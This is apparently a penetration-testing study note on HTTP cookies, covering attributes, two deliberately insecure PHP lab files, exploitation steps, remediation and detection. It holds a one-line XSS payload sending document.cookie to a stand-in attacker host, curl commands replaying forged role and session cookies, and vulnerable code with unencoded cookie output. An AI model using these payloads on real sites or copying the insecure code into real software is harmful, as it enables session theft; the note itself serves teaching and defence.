# Cookies

A cookie is a small named value the server asks the browser to store and send back on subsequent requests, and it is the mechanism almost every web application uses to turn stateless HTTP into an authenticated session.

---

## Overview

HTTP has no memory. Every request arrives independently, so an application that needs to know "this is the user who logged in three requests ago" must attach some identifier to each one. Cookies are the browser-managed way to do that: the server sends `Set-Cookie` in a response, the browser stores the value, and it automatically includes a matching `Cookie` header on every subsequent request that falls within the cookie's scope.

That automatic inclusion is both the point and the problem. Because the browser attaches the cookie without the page asking, a request forged by an unrelated site also carries it — the root of [[Cross-site-Request-Forgery-(CSRF-XSRF)]]. Because the cookie sits in the browser's store, any script executing in the page can read it unless it is protected — the root of cookie theft via [[Cross-Site-Scripting(XSS)]]. Because it travels on every request, a cookie without transport protection is exposed to anyone on the network path.

For a tester, three questions cover most cookie findings:

1. **What is in it?** A session identifier, or the authorisation decision itself? A cookie holding `role=user` or `isAdmin=0` is a client-side trust boundary and is trivially rewritten.
2. **Is the value unpredictable?** A sequential, timestamp-derived, or hard-coded token is guessable, which turns session hijacking into arithmetic.
3. **Which attributes are set?** Missing `Secure`, `HttpOnly`, or `SameSite` each map to a distinct, nameable attack.

> [!warning] Authorised testing only
> Reading, modifying, and replaying cookies means handling live authentication material. Do it only against systems you are explicitly authorised in writing to test, use dedicated test accounts rather than a real user's session, and destroy captured tokens when the engagement ends.

---

## How Cookies Work

### The round trip

The server sets a cookie in a response header:

```http
HTTP/1.1 200 OK
Set-Cookie: SessionID=8f4b2c1e9a; Path=/; Secure; HttpOnly; SameSite=Lax
Content-Type: text/html; charset=UTF-8
```

The browser then attaches it to matching subsequent requests:

```http
GET /account/settings HTTP/1.1
Host: app.example.com
Cookie: SessionID=8f4b2c1e9a
```

Note the asymmetry: `Set-Cookie` carries the attributes, `Cookie` carries only names and values. **The browser never sends the attributes back**, so you can only read `Secure`, `HttpOnly`, `SameSite`, `Path`, and `Domain` from the response that set them — never from a request. This is why the attribute audit has to be done on `Set-Cookie`.

One `Set-Cookie` header sets exactly one cookie; a response setting three cookies sends three headers.

### Scope: which requests carry it

| Attribute | Effect | Default when omitted |
| --- | --- | --- |
| `Domain` | Which host(s) receive the cookie. Setting `Domain=example.com` sends it to `example.com` **and every subdomain**. | Host-only — the exact host that set it, no subdomains. |
| `Path` | Which URL paths receive it. `Path=/admin` sends it only under `/admin`. | The directory of the setting URL. |

Omitting `Domain` is the *more* restrictive choice, which surprises people. Explicitly setting a parent domain widens scope to every subdomain — including any subdomain an attacker manages to control, and including staging or user-content hosts.

`Path` is a scoping convenience, not a security boundary: same-origin JavaScript can read cookies from any path on the origin.

### Lifetime

| Form | Behaviour |
| --- | --- |
| No `Expires` and no `Max-Age` | **Session cookie** — held in memory, discarded when the browser session ends. |
| `Expires=Wed, 21 Oct 2026 07:28:00 GMT` | **Persistent cookie** — written to disk, survives browser restart until that instant. |
| `Max-Age=3600` | Persistent, expressed in seconds from receipt. Takes precedence over `Expires` where both appear. |

Session cookies are the right default for authentication. A persistent authentication cookie sits on disk, survives a restart, and is readable by anything with filesystem access to the profile — which is the mechanism behind [[Brute-forcing-a-Stay-Logged-In-Cookie]]. Setting a past date is also how a cookie is deleted: the server re-sends it with an expired timestamp.

### Security attributes

| Attribute | What it stops | Attack when missing |
| --- | --- | --- |
| `Secure` | Transmission over plaintext HTTP | Network capture of the session token; a single HTTP request to any in-scope host leaks it. |
| `HttpOnly` | `document.cookie` access from JavaScript | XSS payload reads and exfiltrates the session token. |
| `SameSite` | Automatic attachment on cross-site requests | CSRF — a request forged by another site arrives fully authenticated. |

`SameSite` takes three values:

- **`Strict`** — never sent on any cross-site request, including a plain link from another site. Strongest, but a user following an emailed link arrives logged out.
- **`Lax`** — sent on top-level navigations that use a safe method (following a link), withheld from cross-site `POST`, iframes, images, and `fetch`. This is the modern browser default when `SameSite` is not specified, which blunts but does not eliminate CSRF.
- **`None`** — sent on all cross-site requests. **Requires `Secure`**; browsers reject `SameSite=None` without it. Needed for genuine cross-site integrations, and a red flag anywhere else.

> [!note] `Lax` by default is not a fix
> Because the default is now `Lax` rather than `None`, many CSRF attempts fail on modern browsers without the developer doing anything. That is a browser mitigation, not an application control. Cross-site `GET`-based state changes still work under `Lax`, and older clients honour nothing. Anti-CSRF tokens remain required — see [[Cross-site-Request-Forgery-(CSRF-XSRF)]].

### Cookie prefixes

Two name prefixes are enforced by the browser itself rather than being advisory:

- **`__Secure-`** — the browser only accepts the cookie if `Secure` is set and it arrived over HTTPS.
- **`__Host-`** — as above, plus `Path=/` and **no** `Domain` attribute, making it strictly host-only and unsettable by a sibling subdomain.

`__Host-` is the strongest available defence against session fixation from a compromised or attacker-controlled subdomain, and it costs nothing but a rename.

```http
Set-Cookie: __Host-SessionID=8f4b2c1e9a; Path=/; Secure; HttpOnly; SameSite=Lax
```

---

## Vulnerable Code

### cookies.php — no security attributes at all

```bash
vim cookies.php
```

```php
<?php

	// IMPORTANT:
	// Cookies must be set before any HTML output is sent to the browser,
	// unless output buffering is enabled.

	// setcookie(name, value, expire, path, domain, secure, httponly)
	// In this implementation, only name, value, and expiry are used.
	// The following security attributes are NOT set:
	// - Secure   (cookie can be sent over HTTP)
	// - HttpOnly (cookie can be accessed via JavaScript)
	// - SameSite (no CSRF protection)

	$cookie_name = "user";

	// WARNING:
	// Storing static or sensitive values in cookies can lead to security risks
	// if the cookie is intercepted or accessed by client-side scripts.
	$cookie_value = "123456789";

	// Cookie expiration is set to 7 days from creation.
	$cookie_expire = time() + (60 * 60 * 24 * 7);

	// This cookie is created without Secure or HttpOnly flags,
	// making it vulnerable to XSS and man-in-the-middle attacks.
	setcookie($cookie_name, $cookie_value, $cookie_expire);

?>

<!DOCTYPE html>
<html>
<head>
	<meta charset="utf-8">
	<title>Cookies</title>
</head>
<body>

	<pre>
		<?php
			// Displays all cookies accessible to the application
			// This may expose cookie values during debugging or in shared environments.
			print_r($_COOKIE);
		?>
	</pre>

	<?php
		// Accessing the cookie value server-side
		// If this cookie were used for authentication, it could be abused
		// due to missing security attributes.
		echo $_COOKIE['user'];
	?>

</body>
</html>
```

**Defects in this file**

| Line of reasoning | Defect |
| --- | --- |
| `setcookie()` called with only name, value, expiry | No `Secure` — the cookie rides on plaintext HTTP. No `HttpOnly` — `document.cookie` reads it. No `SameSite` set explicitly. |
| `$cookie_value = "123456789"` | A static, guessable, non-random value. If this were an identifier, every user would share it. |
| 7-day persistent lifetime | Written to disk and long-lived; a captured value stays valid for a week. |
| `echo $_COOKIE['user']` | Cookie content reflected into HTML **without output encoding**. A cookie value containing `<script>` executes — this is a reflected XSS sink fed by an attacker-controllable header. |
| `print_r($_COOKIE)` in the page body | Discloses the whole cookie jar to anyone viewing the page, including in screenshots and shared sessions. |

The `echo` line is the most important one and is easy to miss: cookies are attacker-controllable input, and this file trusts them straight into the response body. See [[XSS-Vulnerable-Code-Analysis]].

### cookies-2.php — attributes set, value still broken

```bash
vim cookies-2.php
```

```php
<?php

// IMPORTANT:
// Cookies must be set before any HTML output is sent to the browser,
// unless output buffering is enabled.

// Syntax reference:
// setcookie(name, value, expire, path, domain, secure, httponly)

// Cookie name used to identify the session
$cookie_name = "SessionID";

// WARNING:
// This is a static and predictable value.
// Using hardcoded or low-entropy values for session identifiers
// can lead to session fixation or session hijacking attacks.
$cookie_value = "abc123";

// Domain scope for the cookie.
// Cookies will only be sent to this IP/domain.
// Using an IP address instead of a domain may cause issues in some browsers.
$cookie_domain = "192.0.2.31";

// Path scope for the cookie.
// The cookie will only be sent for requests under /webpentest.
$cookie_path = "/web-pentest";

// Secure flag:
// When set to true, the cookie will only be transmitted over HTTPS.
// If the application is accessed over HTTP, the cookie will not be sent.
$cookie_secure = true;

// HttpOnly flag:
// Prevents JavaScript from accessing the cookie,
// reducing the risk of theft via XSS attacks.
$cookie_httponly = true;

// Cookie expiration time set to 7 days.
// Long-lived session cookies increase the risk of session reuse
// if a cookie is compromised.
$cookie_expire = time() + (60 * 60 * 24 * 7);

// Cookie is created with explicit path, domain, Secure, and HttpOnly attributes.
// SameSite attribute is not set, which may leave the application
// susceptible to CSRF attacks depending on usage.
setcookie(
    $cookie_name,
    $cookie_value,
    $cookie_expire,
    $cookie_path,
    $cookie_domain,
    $cookie_secure,
    $cookie_httponly
);

?>

<!DOCTYPE html>
<html>
<head>
	<meta charset="utf-8">
	<title>Cookies</title>
</head>
<body>

	<pre>
		<?php
			// Prints all cookies available to the current request.
			// Exposing cookies in responses should be avoided
			// outside of debugging or testing environments.
			print_r($_COOKIE);
		?>
	</pre>

	<?php
		// Server-side access to the cookie value.
		// Even with HttpOnly enabled, cookies remain accessible on the server.
		if (isset($_COOKIE[$cookie_name])) {
			echo "Cookie '" . $cookie_name . "' is set!<br>";
			echo "Value is: " . $_COOKIE[$cookie_name];
		} else {
			echo "Cookie '" . $cookie_name . "' is not set.";
		}
	?>

</body>
</html>
```

**What improved and what did not**

`Secure` and `HttpOnly` are now set — real progress. Everything else is still wrong:

- **`$cookie_value = "abc123"` is a hard-coded session identifier.** Every user of this application receives the same `SessionID`. The attribute hardening is irrelevant when the token is a constant; there is nothing to steal because there is nothing secret.
- **`SameSite` is still unset**, so cross-site request behaviour depends entirely on browser defaults.
- **`Secure => true` on an IP-addressed HTTP lab host means the cookie is never sent at all**, which is the usual cause of "my cookie disappeared" during this exercise.
- **`Domain` set to a bare IP address** is not a valid cookie domain in the specification sense and browsers handle it inconsistently; this is why the note's own comment warns about it.
- **The reflection defect persists** — `echo "Value is: " . $_COOKIE[$cookie_name]` is unencoded output of attacker-controllable input.
- **7-day persistence** for something named `SessionID` contradicts the name.

---

## Exploitation

> [!warning] Lab targets only
> Every technique below manipulates authentication material. Run them against your own lab build of these PHP files, DVWA-Lab-Setup, or Owasp-Juice-Shop — never against a system outside a signed authorisation.

### Read the attributes from the response

The audit starts with `Set-Cookie`, because the request never carries the attributes back.

```bash
curl -sS -D - -o /dev/null https://target.example/login | grep -i '^set-cookie'
```

Real output from a public site, showing three cookies with visibly different hardening:

```text
set-cookie: _gh_sess=s1yzvHyeEZQd7cfqTXRQdka%2FsA72rVPP...; path=/; secure; HttpOnly; SameSite=Lax
set-cookie: _octo=GH1.1.787853629.1787198596; expires=Fri, 20 Aug 2027 04:03:16 GMT; domain=.github.com; path=/; secure; SameSite=Lax
set-cookie: logged_in=no; expires=Fri, 20 Aug 2027 04:03:16 GMT; domain=.github.com; path=/; HttpOnly; secure; SameSite=Lax
```

Note the difference in scope: the session cookie is host-only with no `Expires` (a true session cookie), while the two tracking cookies are persistent for a year and scoped to `.github.com` — every subdomain. That contrast is exactly what you are looking for on a target.

`-c` writes the received cookies to a jar file, which is a convenient parsed view:

```bash
curl -sS -c cookies.txt -o /dev/null https://target.example/login
cat cookies.txt
```

### Confirm HttpOnly from the browser

In the browser console on the target origin:

```javascript
document.cookie
```

Cookies marked `HttpOnly` do **not** appear in that output. Any cookie that does appear is readable by an XSS payload. Compare the console output against the `Set-Cookie` list to find the gap.

### Inspect and modify values

Cookie values are frequently encoded rather than encrypted — Base64, URL encoding, or a JSON blob. Decode before concluding the value is opaque:

```bash
echo 'eyJ1c2VyIjoiZ3Vlc3QiLCJyb2xlIjoidXNlciJ9' | base64 -d
```

```text
{"user":"guest","role":"user"}
```

A decodable, unsigned structure carrying a role is a client-side authorisation decision. Re-encode with `role` changed and replay:

```bash
curl -sS -b 'auth=eyJ1c2VyIjoiZ3Vlc3QiLCJyb2xlIjoiYWRtaW4ifQ==' https://target.example/admin
```

If the cookie is a signed token rather than a raw blob, the attack surface moves to signature verification — see [[JSON-Web-Tokens(JWT)]] and [[Cookies-vs-Sessions-vs-Authentication-Tokens-(JWT)]].

### Assess token predictability

Collect many identifiers and look for structure. Sequential counters, embedded timestamps, encoded usernames, and short hex strings are all guessable.

```bash
for i in $(seq 1 20); do
  curl -sS -D - -o /dev/null https://target.example/login \
    | grep -i '^set-cookie: SessionID' 
done
```

Burp Suite's Sequencer performs the statistical version of this analysis; see [[Burp-Suite]] and [[Intruder]]. A hard-coded value like `abc123` in `cookies-2.php` needs no analysis at all.

### Replay and hijack

The whole point of a session cookie is that possession equals identity. Capture one and replay it:

```bash
curl -sS -b 'SessionID=8f4b2c1e9a' https://target.example/account/settings
```

If the application returns the victim's account without re-authenticating, the token alone is the credential. Bind-to-context checks (address, user agent, device fingerprint) are what break this, and their absence is the finding. See [[Types-of-Session-Hijacking]].

### Theft via XSS when HttpOnly is missing

```javascript
new Image().src = 'https://collector.attacker.test/?c=' + encodeURIComponent(document.cookie);
```

This is the concrete consequence of the missing flag in `cookies.php` — one stored or reflected injection and the session is gone. With `HttpOnly` set, the payload returns nothing useful for that cookie. See [[Cross-Site-Scripting(XSS)]] and [[Blind-XSS]].

### Session fixation

If the application accepts a session identifier it did not issue, or does not rotate the identifier at login, an attacker can plant a known value and wait for the victim to authenticate into it. The hard-coded `abc123` in `cookies-2.php` is fixation by construction — the "attacker's" value is already everyone's value. Test by setting an arbitrary `SessionID`, logging in, and checking whether the cookie changed. See [[Session-Management-Vulnerabilities]].

### Scope abuse

A cookie scoped `Domain=.example.com` is sent to every subdomain. If any one of them is attacker-influenced — a user-content host, an abandoned staging box, a third-party-managed marketing subdomain — that host receives the session cookie on every request, and can also *set* cookies that the parent domain will accept. This is the attack the `__Host-` prefix exists to prevent.

---

## Impact

| Missing control | Enabled attack | Typical severity |
| --- | --- | --- |
| No `HttpOnly` | Session token exfiltrated by any XSS in the origin | High |
| No `Secure` | Token captured in plaintext by anyone on the network path | High |
| No `SameSite` and no anti-CSRF token | State-changing requests forged from any site the victim visits | High |
| Predictable or static token value | Session hijacking by guessing; no theft required | Critical |
| Authorisation data in the cookie (`role=`, `isAdmin=`) | Privilege escalation by editing a client-side value | Critical |
| No rotation at login | Session fixation | High |
| `Domain` set to a parent domain | Any subdomain reads or sets the session cookie | High |
| Long persistent lifetime on an auth cookie | Stolen token stays valid for weeks; offline cracking of "remember me" tokens | Medium to high |
| Cookie value reflected unencoded | Reflected XSS through an attacker-controllable header | High |
| Cookie jar printed into the page | Token disclosure via screenshots, screen sharing, support tickets | Medium |

---

## Remediation

1. **Store a reference, never a decision.** The cookie should contain an opaque session identifier and nothing else. Roles, entitlements, prices, and user IDs live server-side, keyed by that identifier.
2. **Generate the identifier from a cryptographically secure source** with sufficient length — in PHP, let the session extension issue it, or use `random_bytes()` and never `rand()`, `uniqid()`, or a counter.
3. **Set every attribute explicitly:** `Secure`, `HttpOnly`, `SameSite=Lax` (or `Strict` where usability permits), `Path=/`, and **no** `Domain` unless subdomain sharing is a deliberate requirement.
4. **Adopt the `__Host-` prefix** for session cookies. The browser then enforces host-only, `Path=/`, `Secure` scoping for you.
5. **Use session cookies, not persistent ones,** for authentication. Implement "remember me" as a separate, single-use, rotating token with its own expiry — never by extending the session cookie's lifetime.
6. **Regenerate the session identifier at every privilege change** — login, elevation, and logout — to eliminate fixation.
7. **Keep anti-CSRF tokens** even with `SameSite` set. `SameSite` is a browser-side mitigation with gaps; the token is the application-side control.
8. **Encode cookie values on output** exactly as you would any other untrusted input. `htmlspecialchars($value, ENT_QUOTES, 'UTF-8')` before echoing.
9. **Never print the cookie jar into a response.** Remove debug output before it reaches anything but a local development machine.
10. **Invalidate server-side on logout**, and pair it with `Clear-Site-Data: "cookies"`. Deleting the browser copy is not the same as ending the session.

---

## Secure Example

PHP has supported an options-array form of `setcookie()` since PHP 7.3, and it is the only form that can express `SameSite`. This was verified against **PHP 8.4.22**:

```php
<?php

setcookie('__Host-SessionID', bin2hex(random_bytes(32)), [
    'expires'  => 0,          // session cookie - discarded when the browser closes
    'path'     => '/',        // required by the __Host- prefix
    'secure'   => true,       // required by the __Host- prefix
    'httponly' => true,       // unreadable from document.cookie
    'samesite' => 'Lax',      // withheld from cross-site POST / iframe / fetch
    // NOTE: no 'domain' key - the __Host- prefix forbids it, keeping the
    // cookie host-only so no sibling subdomain can read or set it.
]);

?>
```

To confirm what the array form actually emits, this call was run under PHP 8.4.22:

```php
<?php
setcookie('SessionID', 'abc', [
    'expires'  => 0,
    'path'     => '/',
    'domain'   => 'app.example.com',
    'secure'   => true,
    'httponly' => true,
    'samesite' => 'Lax',
]);
```

and the response header it produced was:

```text
Set-Cookie: SessionID=abc; path=/; domain=app.example.com; secure; HttpOnly; SameSite=Lax
```

Every attribute appears exactly as requested — which is the point of the array form. The positional form used in `cookies-2.php` cannot express `samesite` at all.

In practice, prefer the session extension over hand-rolled cookies, configured once so every session cookie inherits the attributes:

```php
<?php

session_set_cookie_params([
    'lifetime' => 0,
    'path'     => '/',
    'secure'   => true,
    'httponly' => true,
    'samesite' => 'Lax',
]);
session_start();

// Authenticate, then rotate the identifier to defeat session fixation.
if ($credentialsAreValid) {
    session_regenerate_id(true);   // true = delete the old session file
    $_SESSION['user_id'] = $userId;
    $_SESSION['role']    = $role;  // server-side - never in the cookie
}

?>
```

And when a cookie value must be rendered, encode it:

```php
<?php
echo htmlspecialchars($_COOKIE['user'] ?? '', ENT_QUOTES, 'UTF-8');
?>
```

For a fully hardened example including `SameSite=Strict` and `Max-Age`, the raw header form is:

```http
Set-Cookie: __Host-SessionID=6f1a...c92d; Path=/; Max-Age=1800; Secure; HttpOnly; SameSite=Strict
```

---

## Detection & Blue-Team

**Detecting cookie attacks**

- **Session identifier used from two distinct network locations or user agents within a short window** is the highest-signal indicator of a replayed cookie. It is also the control whose absence makes replay trivial in the first place.
- **A sudden change of user agent or address on an existing session** without re-authentication warrants termination and a re-login prompt.
- **High-volume requests carrying malformed, truncated, or systematically incrementing session identifiers** indicate token guessing. Log and rate-limit failed session lookups the same way you rate-limit failed logins — see [[Rate-limiting]].
- **CSP violation reports naming an unfamiliar external host** are the earliest warning of a payload attempting cookie exfiltration; a `connect-src` or `img-src` violation to an unknown domain is worth an immediate alert.
- **Outbound requests to newly seen domains carrying long encoded query strings** in egress logs are the exfiltration itself.
- **Requests arriving with a session cookie but no `Referer`/`Sec-Fetch-Site` consistency** can indicate cross-site forgery attempts against endpoints that should only be reached same-site.

**Proactive controls**

- Assert cookie attributes in CI. Request the login endpoint from an automated test and fail the build if any authentication cookie lacks `Secure`, `HttpOnly`, or `SameSite`. Attribute regressions are common and silent.
- Keep a server-side session store you can enumerate and revoke. If a compromise is suspected you must be able to invalidate every session for a user immediately — impossible with stateless, self-contained cookies unless you maintain a revocation list.
- Bind sessions to a coarse context (address prefix, user agent family) and require re-authentication on change, accepting that mobile network changes will produce some friction.
- Enforce absolute and idle session timeouts server-side. The cookie's `Expires` is a hint the client can ignore; the server's expiry is the control.
- Log session creation, regeneration, and destruction with enough context to reconstruct a hijack after the fact.

---

## References

- [OWASP Cheat Sheet Series — Session Management](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html)
- [OWASP Web Security Testing Guide — Session Management Testing](https://owasp.org/www-project-web-security-testing-guide/)
- [OWASP Application Security Verification Standard (ASVS)](https://owasp.org/www-project-application-security-verification-standard/)
- [MDN — Using HTTP cookies](https://developer.mozilla.org/en-US/docs/Web/HTTP/Cookies)
- [MDN — Set-Cookie](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie)
- [MDN — SameSite cookies](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie/SameSite)
- [PHP manual — setcookie()](https://www.php.net/manual/en/function.setcookie.php)
- [PHP manual — session_regenerate_id()](https://www.php.net/manual/en/function.session-regenerate-id.php)

---

## Related

- [[Cookie-Attributes]] — `Secure`, `HttpOnly`, `SameSite`, `Domain`, `Path`, and `Expires` in detail.
- [[Cookies-vs-Sessions]] — client-side cookie storage versus server-side session state.
- [[Session-Management/Session-Management|Session Management]] — how the cookie fits into the wider session lifecycle.
- [[Session-Management-Vulnerabilities]] — fixation, weak identifiers, and missing invalidation.
- [[Types-of-Session-Hijacking]] — what an attacker does once a cookie is captured.
- [[Cross-Site-Scripting(XSS)]] — the attack `HttpOnly` is designed to blunt.
- [[Cross-site-Request-Forgery-(CSRF-XSRF)]] — the attack `SameSite` and anti-CSRF tokens address.
- [[Cookies-vs-Sessions-vs-Authentication-Tokens-(JWT)]] — where signed tokens change the threat model.
- [[JSON-Web-Tokens(JWT)]] — when the cookie carries a signed token instead of an opaque identifier.
- [[Brute-forcing-a-Stay-Logged-In-Cookie]] — attacking persistent "remember me" cookies.
- [[Crypto-and-Configuration/HTTP-Security-Response-Headers/HTTP-Security-Response-Headers|HTTP Security Response Headers]] — the response-header counterpart to these cookie flags.
- [[XSS-Vulnerable-Code-Analysis]] — reading code for the unencoded-output defect shown above.
- [[Burp-Suite]] — capturing, editing, and replaying cookies through a proxy.
- [[Web-Application-Fundamentals/HTTP-(HyperText-Transfer-Protocol)|HTTP (HyperText Transfer Protocol)]] — the protocol fundamentals underneath `Set-Cookie` and `Cookie`.
- [[Session-Management/Readme|Session Management]] — module hub.
